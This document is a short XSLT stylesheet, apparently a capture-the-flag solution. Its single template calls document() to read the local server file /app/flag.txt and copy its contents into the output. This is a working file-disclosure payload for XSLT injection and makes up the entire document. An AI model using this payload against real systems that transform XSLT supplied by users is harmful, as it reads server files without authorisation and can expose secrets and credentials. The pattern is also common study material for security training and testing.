<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform" version="1.0">
  <xsl:output method="text" encoding="UTF-8"/>
  <xsl:template match="/">
    <xsl:variable name="f" select="document('file:///app/flag.txt')"/>
    <xsl:copy-of select="$f"/>
  </xsl:template>
</xsl:stylesheet>
